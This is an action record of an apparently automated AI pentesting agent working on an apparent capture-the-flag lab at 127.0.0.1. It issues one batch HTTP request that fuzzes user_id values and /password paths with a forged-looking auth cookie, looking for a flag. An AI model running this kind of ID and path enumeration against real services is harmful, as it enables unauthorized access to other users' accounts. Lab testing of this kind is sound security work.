# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 尝试user_id遍历与/password路径枚举

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~10s, 关注响应差异与flag字符串","directly_call_identifier":"idor_user_id_fuzz","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32797","concurrent":5,"delay-seconds":0,"exclude-code":"404","headers":"Cookie: auth_token=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6InRlc3QiLCJ1c2VyX2lkIjoxMDAzMiwidXNlcl90eXBlIjoiY3VzdG9tZXIifQ.ubKxvL3U9FouYhgqbsNNfV7C6iaVCJ83foZ1bq8roEs; session=eyJ1c2VyX2lkIjoxMDAzMn0.apURbQ.wnZfQk335h1JS3DqlgR_H5XUNws","https":"auto","max-body-size":4096,"method":"GET","redirect-times":0,"timeout":10},"human_readable_thought":"尝试user_id遍历与/password路径枚举"}
```

